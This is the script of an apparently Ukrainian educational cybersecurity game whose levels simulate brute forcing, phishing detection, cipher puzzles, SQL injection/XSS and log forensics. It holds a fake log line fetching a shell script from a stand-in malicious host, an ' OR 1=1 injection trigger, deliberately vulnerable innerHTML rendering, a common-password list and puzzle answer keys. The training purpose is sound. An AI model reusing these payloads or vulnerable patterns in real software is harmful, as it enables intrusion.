const navItems = document.querySelectorAll('.nav-item');
const selectionScreen = document.getElementById('selection-screen');
const levelScreen = document.getElementById('level-screen');

const levelIntel = {
    'level-1': {
        title: "Брутфорс (Перебір)",
        description: "Метод підбору пароля шляхом систематичного перевіряння всіх можливих комбінацій. У цьому завданні ви використовуєте словникову атаку для доступу до адмін-панелі."
    },
    'level-2': {
        title: "Фішинг-аналіз",
        description: "Розпізнавання шкідливих електронних листів. Ваше завдання — вивчити заголовки, посилання та вкладення, щоб відрізнити легітимні повідомлення від спроб крадіжки даних."
    },
    'level-3': {
        title: "Криптографія та Стеганографія",
        description: "Дешифрування прихованих даних. Ви використовуєте шифр Цезаря (зсув алфавіту) та Base64, щоб прочитати перехоплені повідомлення хакерського угруповання."
    },
    'level-4': {
        title: "Ін'єкції (SQLi & XSS)",
        description: "Експлуатація вразливостей коду. SQL-ін'єкція дозволяє обійти логіку бази даних, а XSS (міжсайтовий скриптинг) — впровадити шкідливий скрипт у браузер користувача."
    },
    'level-5': {
        title: "Аналіз інцидентів (Logs)",
        description: "Робота офіцера безпеки (SOC). Вам потрібно проаналізувати серверні логи, знайти IP-адресу зловмисника та визначити 'нульового пацієнта' — точку входу в систему."
    }
};

function hideAllSections() {
    document.querySelectorAll('main section').forEach(section => {
        section.style.display = 'none';
        section.classList.remove('active');
    });
}

function showSection(sectionId) {
    hideAllSections();

    const target = document.getElementById(sectionId);

    if (target) {
        target.style.display = 'block';
        target.classList.add('active');
    }
}

navItems.forEach(item => {
    item.addEventListener('click', e => {
        e.preventDefault();

        navItems.forEach(nav => nav.classList.remove('active'));
        item.classList.add('active');

        const target = item.dataset.target;

        if (target === 'dashboard-section') {
            showSection('selection-screen');
            updateMenuStatus();
            return;
        }

        showSection(target);
    });
});

function initPrestory() {
    const prestorySection = document.getElementById('prestory-section');
    if (prestorySection) {
        const paragraphs = prestorySection.querySelectorAll('.intel-text p');
        paragraphs.forEach((p, index) => {
            p.style.opacity = '0';
            setTimeout(() => {
                p.style.transition = 'opacity 1s ease-in';
                p.style.opacity = '1';
            }, index * 500);
        });
    }
}

function showSection(sectionId) {
    const allSections = document.querySelectorAll('main section, section[id^="level"]');
    allSections.forEach(sec => {
        sec.style.display = 'none';
        sec.classList.remove('active');
    });

    const target = document.getElementById(sectionId);
    if (target) {
        target.style.display = 'block';
        target.classList.add('active');
    }
}

function saveLevelProgress(levelId) {
    let progress = JSON.parse(localStorage.getItem('cyberGameProgress')) || [];
    if (!progress.includes(levelId)) {
        progress.push(levelId);
        localStorage.setItem('cyberGameProgress', JSON.stringify(progress));
    }
    updateMenuStatus();
}

function updateMenuStatus() {
    const progress = JSON.parse(localStorage.getItem('cyberGameProgress')) || [];
    const allLevels = ['level-1', 'level-2', 'level-3', 'level-4', 'level-5', 'level-6'];
    const icons = ['bi-shield', 'bi-bullseye', 'bi-terminal', 'bi-bug', 'bi-clock', 'bi-shield-slash'];

    allLevels.forEach((levelId, index) => {
        const levelElement = document.querySelector(`[data-level-id="${levelId}"]`);
        if (!levelElement) return;

        const statusSpan = levelElement.querySelector('.case-status span');
        const iconContainer = levelElement.querySelector('.case-icon');
        const doneIndicator = levelElement.querySelector('.case-doneOrNot');

        if (progress.includes(levelId)) {
            levelElement.classList.remove('locked');
            levelElement.classList.add('open', 'resolved');
            if (statusSpan) {
                statusSpan.innerText = "Виконано";
                statusSpan.style.color = "#00ff41";
            }
            if (iconContainer) iconContainer.innerHTML = '<i class="bi bi-shield-check"></i>';
            if (doneIndicator) doneIndicator.innerHTML = '<i class="bi bi-check-circle"></i>';
        } else if (index === 0 || progress.includes(allLevels[index - 1])) {
            levelElement.classList.remove('locked', 'resolved');
            levelElement.classList.add('open');
            if (statusSpan) {
                statusSpan.innerText = "Відкрито";
                statusSpan.style.color = "#00f3ff";
            }
            if (iconContainer) iconContainer.innerHTML = `<i class="bi ${icons[index]}"></i>`;
            if (doneIndicator) doneIndicator.innerHTML = '';
        } else {
            levelElement.classList.remove('open', 'resolved');
            levelElement.classList.add('locked');
            if (statusSpan) {
                statusSpan.innerText = "Заблоковано";
                statusSpan.style.color = "#818181";
            }
            if (iconContainer) iconContainer.innerHTML = '<i class="bi bi-lock"></i>';
            if (doneIndicator) doneIndicator.innerHTML = '<i class="bi bi-lock-fill" style="font-size: 12px; opacity: 0.5;"></i>';
        }
    });
}

document.addEventListener('DOMContentLoaded', updateMenuStatus);

navItems.forEach(item => {
    item.addEventListener('click', (e) => {
        e.preventDefault();
        const targetClass = item.getAttribute('data-target');
        navItems.forEach(nav => nav.classList.remove('active'));
        item.classList.add('active');

        if (targetClass === 'dashboard-section') {
            showSection('selection-screen');
            updateMenuStatus();
        } else {
            const section = document.querySelector(`.${targetClass}`);
            if (section) {
                showSection(section.id || targetClass);
                section.style.display = 'block';
            }
        }
    });
});

function backToMenu() {
    showSection('selection-screen');
    updateMenuStatus();
}

function startLevel(levelTitle) {
showSection('level-screen');
    const titleElement = document.getElementById('current-level-title');
    const descElement = document.getElementById('level-1-desc');
    
    if (titleElement) titleElement.innerText = levelTitle;
    if (descElement) descElement.innerText = levelIntel['level-1'].description;
    
    resetLevelState();
}

function handleStartChapterTwo(title) {
    const progress = JSON.parse(localStorage.getItem('cyberGameProgress')) || [];
    if (progress.includes('level-1')) {
        startChapterTwo(title);
    }
}

const dateEl = document.getElementById('current-date');
if (dateEl) {
    const now = new Date();
    dateEl.innerText = now.toLocaleDateString('uk-UA') + " " + now.toLocaleTimeString('uk-UA', { hour: '2-digit', minute: '2-digit' });
}

const passwords = ["123456", "password", "qwerty", "admin123", "dev2024", "letmein", "root", "dev_admin", "OmniCorp2025"];

function resetLevelState() {
    const statusBox = document.getElementById('statusBox');
    const welcomeMsg = document.getElementById('welcomeMsg');
    const rewardText = document.getElementById('rewardText');
    const nextBtn = document.getElementById('nextBtn');
    const toolDisplay = document.getElementById('toolDisplay');
    const runBtn = document.getElementById('runBtn');

    if (statusBox) {
        statusBox.innerText = "ДОСТУП ЗАБОРОНЕНО";
        statusBox.classList.remove("status-box-granted");
    }
    if (welcomeMsg) welcomeMsg.innerText = "";
    if (rewardText) rewardText.innerText = "";
    if (nextBtn) nextBtn.style.display = "none";
    if (toolDisplay) toolDisplay.innerText = "ГОТОВНІСТЬ...";
    if (runBtn) runBtn.disabled = false;
}

const runBtn = document.getElementById("runBtn");
if (runBtn) {
    runBtn.addEventListener("click", () => {
        const startBruteForceTusk = document.getElementById("startBruteForceLi");
        const authAway = document.getElementById('aaa');
        const statusBox = document.getElementById('statusBox');
        const toolDisplay = document.getElementById('toolDisplay');
        const nextBtn = document.getElementById('nextBtn');
        const welcomeMsg = document.getElementById('welcomeMsg');
        const rewardText = document.getElementById('rewardText');

        if (startBruteForceTusk) {
            startBruteForceTusk.classList.remove('active');
            startBruteForceTusk.classList.add('done');
        }
        if (authAway) authAway.classList.add('active');
        runBtn.disabled = true;
        let i = 0;
        if (statusBox) statusBox.innerText = "БРУТФОРС...";
        const interval = setInterval(() => {
            toolDisplay.innerText = "Спроба: " + passwords[i];
            i = (i + 1) % passwords.length;
        }, 150);
        setTimeout(() => {
            clearInterval(interval);
            if (authAway) {
                authAway.classList.remove('active');
                authAway.classList.add('done');
            }
            toolDisplay.innerText = "ПАРОЛЬ ЗНАЙДЕНО";
            if (statusBox) {
                statusBox.innerText = "ДОСТУП НАДАНО";
                statusBox.classList.add("status-box-granted");
            }
            if (welcomeMsg) welcomeMsg.innerText = "Вітаємо, Dev_Admin.";
            if (rewardText) rewardText.innerText = "Місію виконано. +100 XP.";
            if (nextBtn) nextBtn.style.display = "block";
            saveLevelProgress('level-1');
        }, 4000);
    });
}

const phishingData = [
    { from: "IT-Відділ <support@omnicorp.ua>", subj: "Планове оновлення системи безпеки", body: "Шановний співробітнику, сьогодні о 21:00 відбудеться планове оновлення. Збережіть ваші документи.", link: "https://omnicorp.ua/internal/updates", isLegit: true, redFlags: ["Офіційний домен компанії.", "Текст не вимагає термінових дій або паролів."] },
    { from: "ПриватБанк <security.verif-online@gmail.com>", subj: "Вашу карту заблоковано!", body: "Помічена підозріла активність. Підтвердіть свою особу, щоб уникнути блокування рахунку.", link: "http://prival-secure-web.net/verify", isLegit: false, redFlags: ["Використання безкоштовної пошти gmail.", "Посилання веде на незрозумілий домен .net.", "Залякування блокуванням."] },
    { from: "Бухгалтерія <finance@omnicorp.ua>", subj: "Розрахунковий лист за жовтень", body: "Детальна інформація про нарахування заробітної плати у вкладенні.", link: "Salary_Oct_2024.pdf", isLegit: true, redFlags: ["Очікуваний лист.", "Формат файлу .pdf є стандартним для документів."] },
    { from: "Microsoft Outlook <no-reply@microsoft-security.com>", subj: "Незвичний вхід у систему", body: "Ми помітили вхід у ваш акаунт з IP-адреси в іншій країні. Якщо це були не ви, натисніть тут:", link: "https://microsoft-login-verify.com/secure", isLegit: false, redFlags: ["Домен microsoft-security.com не є офіційним доменом Microsoft.", "Створення відчуття паніки."] },
    { from: "Кур'єр Нова Пошта <delivery@novaposhta.ua>", subj: "Ваша посилка прибула", body: "Очікуйте доставку за адресою офісу. Номер накладної: 20450012345678.", link: "https://novaposhta.ua/tracking/20450012345678", isLegit: true, redFlags: ["Офіційний домен.", "Коректний формат номера накладної."] },
    { from: "HR Директор <hr.omnicorp@ukr.net>", subj: "Новий графік відпусток", body: "Ознайомтеся з графіком на наступний рік та підтвердіть свою дату.", link: "Graph_2025.exe", isLegit: false, redFlags: ["HR використовує особисту пошту ukr.net замість корпоративної.", "Документ має розширення .exe."] },
    { from: "Google Cloud <cloud-noreply@google.com>", subj: "Звіт про використання ресурсів", body: "Ваш щомісячний звіт про використання хмарного сховища готовий до перегляду.", link: "https://console.cloud.google.com/billing", isLegit: true, redFlags: ["Офіційна адреса google.com.", "HTTPS протокол."] },
    { from: "Netflix Support <billing@netflix-promo.info>", subj: "Проблема з оплатою підписки", body: "Ми не змогли списати кошти. Оновіть дані вашої карти, щоб отримати 3 місяці безкоштовно.", link: "https://netflix-update-card.com", isLegit: false, redFlags: ["Домен .info часто використовується для спаму.", "Обіцянка 'безкоштовних місяців' як приманка."] },
    { from: "Адміністрація <admin@omnicorp.ua>", subj: "Опитування щодо задоволеності роботою", body: "Будь ласка, приділіть 2 хвилини для покращення нашого офісу.", link: "https://forms.google.com/omnicorp-survey-2024", isLegit: true, redFlags: ["Використання відомого сервісу опитувань Google Forms.", "Відсутність запитів на паролі."] },
    { from: "Facebook <security-alert@fb-meta-support.com>", subj: "Вашу сторінку буде видалено", body: "На вашу сторінку надійшло багато скарг. Підтвердіть право власності, інакше аккаунт видалять через 24 години.", link: "https://fb-meta-support.com/appeal/123", isLegit: false, redFlags: ["Жорсткий дедлайн.", "Неофіційний домен fb-meta-support.com."] }
];

let currentStep = 0;
let phishingScore = 0;

function startChapterTwo(title) {
    showSection('level-2');
    currentStep = 0;
    phishingScore = 0;
    
    document.getElementById('current-level-title-two').innerText = title;
    
    const descEl = document.getElementById('level-2-desc');
    if (descEl) descEl.innerText = levelIntel['level-2'].description;

    document.getElementById('current-score').innerText = "0 / 10";
    document.getElementById('choice-controls').style.display = 'flex';
    renderPhishingStep();
}

function renderPhishingStep() {
    const data = phishingData[currentStep];
    const counter = document.querySelector("#level-2 #email-counter");
    const content = document.querySelector("#level-2 #email-dynamic-content");
    if (counter) counter.innerText = `Повідомлення ${currentStep + 1} з ${phishingData.length}`;
    if (content) {
        content.innerHTML = `
            <div style="margin-bottom:10px;"><b>Від:</b> ${data.from}</div>
            <div style="margin-bottom:10px;"><b>Тема:</b> ${data.subj}</div>
            <p>${data.body}</p>
            <a href="#" style="color:#00f3ff;">${data.link}</a>
        `;
    }
}

function checkAnswer(userChoice) {
    const data = phishingData[currentStep];
    const isCorrect = userChoice === data.isLegit;
    const overlay = document.getElementById('explanation-overlay');
    const resultTitle = document.getElementById('result-title');
    const explanationText = document.getElementById('explanation-text');

    if (isCorrect) {
        phishingScore++;
        resultTitle.innerText = "АНАЛІЗ ВІРНИЙ";
        resultTitle.style.color = "#00ff41";
    } else {
        phishingScore = 0;
        currentStep = 0;
        resultTitle.innerText = "АНАЛІЗ НЕВІРНИЙ";
        resultTitle.style.color = "#ff4141";
    }

    let flagsHtml = `<div style="border: 1px solid ${isCorrect ? '#00ff41' : '#ff4141'}; padding: 15px; margin-top: 10px; background: rgba(0,0,0,0.5);">`;
    flagsHtml += `<strong style="color: #ff4141; display: block; margin-bottom: 5px;">ВИЯВЛЕНІ ОЗНАКИ:</strong>`;
    flagsHtml += `<ul style="text-align: left; margin: 0; padding-left: 20px;">`;
    data.redFlags.forEach(flag => { flagsHtml += `<li>${flag}</li>`; });
    flagsHtml += `</ul></div>`;

    explanationText.innerHTML = isCorrect
        ? `Правильно! Це був ${data.isLegit ? 'легітимний лист' : 'фішинговий напад'}.<br>${flagsHtml}`
        : `Помилка! Система під загрозою. Спробуйте знову.<br>${flagsHtml}`;

    document.getElementById('current-score').innerText = `${phishingScore} / ${phishingData.length}`;
    if (overlay) overlay.classList.add('active');
}

function nextEmail() {
    const overlay = document.getElementById('explanation-overlay');
    if (overlay) overlay.classList.remove('active');
    if (phishingScore === 0 && currentStep === 0) {
        renderPhishingStep();
        return;
    }
    currentStep++;
    if (currentStep < phishingData.length) {
        renderPhishingStep();
    } else {
        showLevelComplete();
    }
}

function showLevelComplete() {
    const content = document.querySelector("#level-2 #email-dynamic-content");

    if (content) {
        content.innerHTML = `
            <div class="mission-complete-card">
                
                <div class="complete-icon">
                    <i class="bi bi-shield-check"></i>
                </div>

                <h2>РОЗДІЛ ЗАВЕРШЕНО</h2>

                <p class="complete-subtitle">
                    Усі фішингові повідомлення успішно проаналізовані.
                </p>

                <div class="complete-stats">
                    <div class="stat-box">
                        <span class="stat-label">SCORE</span>
                        <span class="stat-value">${phishingScore}/${phishingData.length}</span>
                    </div>

                    <div class="stat-box">
                        <span class="stat-label">THREATS DETECTED</span>
                        <span class="stat-value">100%</span>
                    </div>
                </div>

                <button id="chapter3-btn" class="cyber-btn">
                    PROCEED TO CH.3
                </button>

            </div>
        `;

        document
            .getElementById("chapter3-btn")
            .addEventListener("click", startChapterThree);
    }

    document.getElementById('choice-controls').style.display = 'none';

    saveLevelProgress('level-2');

    const proceedBtn = document.getElementById('proceedBtn');

    if (proceedBtn) {
        proceedBtn.disabled = false;
        proceedBtn.style.opacity = "1";
    }
}

function startChapterThree() {
    showSection('level-3');
    
    const titleEl = document.getElementById('current-level-title-three');
    const descEl = document.getElementById('level-3-desc');
    
    if (titleEl) titleEl.innerText = "Розділ 3: Приховане послання";
    if (descEl) descEl.innerText = levelIntel['level-3'].description;
}

const CTF_ANSWERS = {
    caesar: "GHOST_PROTOCOL_INITIATED_MEET_AT_NODE_7",
    base64: "you_on_the_right_way_GHOST"
};

const ctfSlider = document.getElementById('ctf-slider');
const ctfToolOut = document.getElementById('ctf-tool-out');

function caesarCipher(str, shift) {
    return str.replace(/[A-Z]/g, (char) => {
        let code = char.charCodeAt(0);
        let shiftedCode = ((code - 65 + shift + 26) % 26) + 65;
        return String.fromCharCode(shiftedCode);
    });
}

if (ctfSlider) {
    ctfSlider.addEventListener('input', (e) => {
        const shift = parseInt(e.target.value);
        if (ctfToolOut) ctfToolOut.innerText = caesarCipher("KLSWX_TVSXSGSP_MRMXMEXIH_QIIX_EX_RSHI_7", -shift);
    });
}

const verifyCtfBtn = document.getElementById('verify-ctf');
const proceedBtn3 = document.getElementById('proceedBtn3');

if (verifyCtfBtn) {
    verifyCtfBtn.addEventListener('click', () => {
        const userCaesar = document.getElementById('ans-caesar').value.trim().toUpperCase();
        const userBase64 = document.getElementById('ans-base64').value.trim();

        if (userCaesar === CTF_ANSWERS.caesar && userBase64 === CTF_ANSWERS.base64) {
            const statusMsg = document.getElementById('ctf-status');
            if (statusMsg) statusMsg.style.display = 'block';
            if (proceedBtn3) {
                proceedBtn3.disabled = false;
                proceedBtn3.style.opacity = "1";
            }
            verifyCtfBtn.innerText = "VERIFIED";
            verifyCtfBtn.style.color = "#00ff41";
            verifyCtfBtn.disabled = true;
            document.getElementById('ans-caesar').style.borderColor = "#00ff41";
            document.getElementById('ans-base64').style.borderColor = "#00ff41";
            saveLevelProgress('level-3');
        } else {
            verifyCtfBtn.innerText = "ACCESS DENIED - RETRY";
            verifyCtfBtn.style.color = "#ff4141";
            setTimeout(() => {
                verifyCtfBtn.innerText = "VERIFY CODES";
                verifyCtfBtn.style.color = "";
            }, 2000);
        }
    });
}

const proceedBtn = document.getElementById('proceedBtn');
if (proceedBtn) {
    proceedBtn.onclick = () => {
        const progress = JSON.parse(localStorage.getItem('cyberGameProgress')) || [];
        if (progress.includes('level-2')) {
            startChapterThree();
        }
    };
}

function startChapterFour(title) {
    showSection('level-4');
    const titleEl = document.getElementById('current-level-title-four');
    const descEl = document.getElementById('level-4-desc');
    
    if (titleEl) titleEl.innerText = title;
    if (descEl) descEl.innerText = levelIntel['level-4'].description;
}

const sqlUser = document.getElementById('sql-user');
const sqlPass = document.getElementById('sql-pass');
const sqlDisplay = document.getElementById('sql-query-display');
const proceedBtn4 = document.getElementById('proceedBtn4');

function updateSQL() {
    if (!sqlUser || !sqlPass || !sqlDisplay) return;
    const query = `SELECT * FROM users WHERE user = '${sqlUser.value}' AND pass = '${sqlPass.value}'`;
    sqlDisplay.textContent = query;

    if (sqlUser.value.includes("' OR 1=1")) {
        const status = document.getElementById('sql-status');
        if (status) status.style.display = 'block';
        if (proceedBtn4) proceedBtn4.disabled = false;
        saveLevelProgress('level-4');
    }
}

if (sqlUser) sqlUser.addEventListener('input', updateSQL);
if (sqlPass) sqlPass.addEventListener('input', updateSQL);

const xssInput = document.getElementById('xss-input-field');
const renderSafe = document.getElementById('render-safe');
const renderVuln = document.getElementById('render-vuln');

if (xssInput) {
    xssInput.addEventListener('input', () => {
        const val = xssInput.value;
        if (renderSafe) renderSafe.textContent = val;
        if (renderVuln) renderVuln.innerHTML = val;
    });
}

document.querySelectorAll('.case-card').forEach(card => {
    card.addEventListener('click', () => {
        const levelId = card.getAttribute('data-level-id');
        const title = card.querySelector('h4')?.innerText || "";
    
        if (card.classList.contains('locked')) {
            console.log("Level is locked");
            return;
        }

        switch(levelId) {
            case 'level-1': startLevel(title); break;
            case 'level-2': startChapterTwo(title); break;
            case 'level-3': startChapterThree(); break;
            case 'level-4': startChapterFour(title); break;
            case 'level-5': startChapterFive(title); break;
        }


        setTimeout(() => {
            const activeSection = document.querySelector('section.active');
            if (activeSection) {
                const descBox = activeSection.querySelector('.intel-description') || 
                                document.getElementById(`${levelId}-desc`);
                if (descBox && levelIntel[levelId]) {
                    descBox.innerText = levelIntel[levelId].description;
                }
            }
        }, 60);
    });
});

updateMenuStatus();

// Level 5

const logData = [
    { time: "23:01:45", ip: "192.168.1.105", action: "USER_LOGIN", status: "SUCCESS", detail: "dev_admin", isTarget: false },
    { time: "23:02:12", ip: "192.168.1.105", action: "FILE_READ", status: "SUCCESS", detail: "/var/www/config.php", isTarget: false },
    { time: "23:05:33", ip: "10.0.0.52", action: "DB_QUERY", status: "FAILED", detail: "SELECT * FROM users WHERE username='admin' --", isTarget: true },
    { time: "23:05:35", ip: "10.0.0.52", action: "DB_QUERY", status: "SUCCESS", detail: "SELECT * FROM users WHERE username='admin' OR 1=1 --", isTarget: false },
    { time: "23:05:36", ip: "10.0.0.52", action: "USER_LOGIN", status: "SUCCESS", detail: "admin (BYPASS)", isTarget: false },
    { time: "23:06:10", ip: "10.0.0.52", action: "SYSTEM_CMD", status: "SUCCESS", detail: "wget http://malicious.io/shell.sh", isTarget: false }
];

let selectedLogIndex = null;

function startChapterFive(title) {
    showSection('level-5');
    const titleEl = document.getElementById('current-level-title-five');
    const descEl = document.getElementById('level-5-desc');
    
    if (titleEl) titleEl.innerText = title;
    if (descEl) descEl.innerText = levelIntel['level-5'].description;
}

function inspectLog(element, index) {
    document.querySelectorAll('.log-entry').forEach(el => el.classList.remove('active'));
    element.classList.add('active');
    selectedLogIndex = index;
    
    const data = logData[index];
    const inspector = document.getElementById('inspector-content');
    const flagBtn = document.getElementById('flag-patient-zero');
    
    inspector.innerHTML = `
        <div class="event-details">
            <span class="detail-label">TIME:</span> <span>${data.time}</span>
            <span class="detail-label">SOURCE IP:</span> <span>${data.ip}</span>
            <span class="detail-label">ACTION:</span> <span>${data.action}</span>
            <span class="detail-label">STATUS:</span> <span>${data.status}</span>
        </div>
        ${data.action === 'DB_QUERY' ? `<div class="sql-preview" style="margin-bottom: 15px">SQL QUERY:<br>${data.detail}</div>` : `<div class="sql-preview" style="color:#00ff88">DETAIL:<br>${data.detail}</div>`}
    `;
    
    flagBtn.disabled = false;
    document.getElementById('hint-text').innerText = "";
}

document.getElementById('flag-patient-zero')?.addEventListener('click', () => {
    const hint = document.getElementById('hint-text');
    const proceed = document.getElementById('proceedBtn5');
    
    if (selectedLogIndex === 2) {
        hint.style.color = "#00ff88";
        hint.innerText = "PATIENT ZERO IDENTIFIED. INTRUSION PATH CONFIRMED.";
        proceed.disabled = false;
        saveLevelProgress('level-5');
    } else {
        hint.style.color = "#ff4444";
        hint.innerText = "Not the final exfiltration event. Keep looking.";
    }
});

// Level 6

const finalDialogue = {
    start: {
        text: "Ghost: Отже... ти таки знайшов мене.",
        options: [
            { text: "> ТВОЮ IP АДРЕСУ ІЗОЛЬОВАНО. ВСЕ СКІНЧЕНО.", next: "threat" },
            { text: "> НАВІЩО ТИ ЦЕ РОБИШ, GHOST?", next: "motive" }
        ]
    },
    motive: {
        text: "Ghost: Я розкриваю правду. OmniCorp корумпована настільки, що її не виправити.",
        options: [
            { text: "> ДІЇ OMNICORP МАЄ ОЦІНЮВАТИ СУД, А НЕ ТИ.", next: "threat" },
            { text: "> ТИ ЗЛОЧИНЕЦЬ, GHOST.", next: "threat" }
        ]
    },
    threat: {
        text: "Ghost: Я вже активував фінальний Payload. 450MB їхніх брудних секретів стануть публічними за 3 хвилини.",
        options: [
            { text: "> Я ПРИПИНЯЮ ТВІЙ ДОСТУП ЗАРАЗ.", next: "counter" }
        ]
    },
    counter: {
        text: "Ghost: Хіба що ти зможеш це зупинити.",
        options: [
            { text: "> ЗАПУСКАЮ COUNTERMEASURES.", next: "final" }
        ]
    }
};

function startChapterSix(title) {
    showSection('level-6');
    const titleEl = document.getElementById('current-level-title-six');
    if (titleEl) titleEl.innerText = title;
    
    const chatBox = document.getElementById('ghost-chat-box');
    if (chatBox) chatBox.innerHTML = "";
    
    const actionArea = document.getElementById('player-action-area');
    if (actionArea) actionArea.style.display = 'none';

    renderDialogueStep('start');
}

function renderDialogueStep(stepKey) {
    const step = finalDialogue[stepKey];
    const chatBox = document.getElementById('ghost-chat-box');
    const optionsContainer = document.getElementById('dialogue-options');
    
    if (!chatBox || !optionsContainer) return;
    
    optionsContainer.innerHTML = "";

    typeWriter(step.text, "ghost-chat-box", 40, () => {
        step.options.forEach(opt => {
            const btn = document.createElement('button');
            btn.className = "terminal-input-btn";
            btn.style.display = "block";
            btn.style.width = "100%";
            btn.style.marginBottom = "10px";
            btn.innerText = opt.text;
            btn.onclick = () => {
                chatBox.innerHTML += `<br><br><span style="color: #888">${opt.text}</span><br><br>`;
                if (opt.next === 'final') {
                    executeFinalShutdown();
                } else {
                    renderDialogueStep(opt.next);
                }
            };
            optionsContainer.appendChild(btn);
        });
        document.getElementById('player-action-area').style.display = 'block';
    });
}

function typeWriter(text, elementId, speed, callback) {
    let i = 0;
    const element = document.getElementById(elementId);
    if (!element) return;

    function type() {
        if (i < text.length) {
            element.innerHTML += text.charAt(i);
            i++;
            setTimeout(type, speed);
        } else if (callback) {
            callback();
        }
    }
    type();
}

function executeFinalShutdown() {
    const chatBox = document.getElementById('ghost-chat-box');
    const optionsContainer = document.getElementById('dialogue-options');
    if (optionsContainer) optionsContainer.innerHTML = "";

    if (chatBox) {
        chatBox.innerHTML += `<div id="shutdown-progress" style="margin-top:20px;">
            <p style="color: #ff4141; font-weight: bold; text-align: center;">LINK SEVERED</p>
            <div style="width: 100%; height: 10px; border: 1px solid #333; background: #000;">
                <div id="neutralize-bar" style="width: 0%; height: 100%; background: #00ff41; transition: width 3s linear;"></div>
            </div>
            <p id="payload-status" style="color: #00ff41; font-size: 12px; text-align: center; margin-top: 5px;">PAYLOAD NEUTRALIZED: 0%</p>
        </div>`;
    }

    setTimeout(() => {
        const bar = document.getElementById('neutralize-bar');
        if (bar) bar.style.width = "100%";
        
        let progress = 0;
        const interval = setInterval(() => {
            progress += 1;
            const status = document.getElementById('payload-status');
            if (status) status.innerText = `PAYLOAD NEUTRALIZED: ${progress}%`;
            if (progress >= 100) clearInterval(interval);
        }, 30);

        setTimeout(() => {
            const dot = document.querySelector('.target-dot');
            const loc = document.getElementById('loc-status');
            const stats = document.getElementById('final-stats');
            
            if (dot) dot.style.display = 'block';
            if (loc) loc.innerText = "LOCKED (LONDON, UK)";
            if (stats) stats.style.display = 'block';
            
            saveLevelProgress('level-6');
        }, 3100);
    }, 100);
}

document.addEventListener("DOMContentLoaded", () => {
  const terminalInput = document.getElementById("terminalInput");
  const terminalOutput = document.getElementById("terminalOutput");

  const commandHistory = [];
  let historyIndex = -1;

  const commands = {
    help: () => `
Available commands:

help
clear
about
status
whoami
date
echo
ls
`,

    about: () => `
OmniCorp Secure Terminal
Version: 9.0.4
Access Level: INTERNAL
`,

    status: () => `
SYSTEM STATUS: ONLINE
THREAT LEVEL: ELEVATED
NETWORK: ACTIVE
`,

    whoami: () => "root",

    date: () => new Date().toString(),

    ls: () => `
/history
/dashboard
/characters
/terminal
/progress
`,

    clear: () => {
      terminalOutput.innerHTML = "";
      return "";
    },

    echo: (args) => args.join(" "),
  };

  function printLine(text = "", className = "output-line") {
    const line = document.createElement("div");
    line.className = className;
    line.innerHTML = text.replace(/\n/g, "<br>");
    terminalOutput.appendChild(line);
    terminalOutput.scrollTop = terminalOutput.scrollHeight;
  }

  function runCommand(input) {
    if (!input.trim()) return;

    printLine(
      `<span style="color:#00ff99">$</span> ${input}`,
      "input-line"
    );

    commandHistory.push(input);
    historyIndex = commandHistory.length;

    const parts = input.trim().split(" ");
    const command = parts[0].toLowerCase();
    const args = parts.slice(1);

    if (commands[command]) {
      const result = commands[command](args);

      if (result) {
        printLine(result);
      }
    } else {
      printLine(`Command not found: ${command}`);
    }
  }

  terminalInput.addEventListener("keydown", (e) => {
    if (e.key === "Enter") {
      const value = terminalInput.value;

      runCommand(value);

      terminalInput.value = "";
    }

    if (e.key === "ArrowUp") {
      e.preventDefault();

      if (historyIndex > 0) {
        historyIndex--;
        terminalInput.value = commandHistory[historyIndex];
      }
    }

    if (e.key === "ArrowDown") {
      e.preventDefault();

      if (historyIndex < commandHistory.length - 1) {
        historyIndex++;
        terminalInput.value = commandHistory[historyIndex];
      } else {
        historyIndex = commandHistory.length;
        terminalInput.value = "";
      }
    }
  });

  document.querySelector(".terminal-window")
    .addEventListener("click", () => {
      terminalInput.focus();
    });
});


